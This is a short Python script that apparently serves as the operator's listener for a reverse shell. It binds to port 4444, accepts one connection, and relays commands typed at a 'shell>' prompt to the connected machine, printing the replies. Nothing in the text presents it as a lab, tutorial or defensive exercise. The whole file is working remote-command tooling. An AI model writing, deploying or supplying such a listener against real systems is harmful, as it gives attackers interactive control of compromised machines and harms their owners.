import socket
import subprocess
import threading

HOST = '0.0.0.0'
PORT = 4444

def handle_client(conn, addr):
    print(f'[+] Connection from {addr}')
    while True:
        try:
            cmd = input('shell> ')
            if cmd.lower() == 'exit':
                conn.send(b'exit\n')
                break
            conn.send((cmd + '\n').encode())
            response = conn.recv(4096).decode()
            print(response)
        except:
            break
    conn.close()

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
print(f'[*] Listening on port {PORT}...')
conn, addr = s.accept()
handle_client(conn, addr)
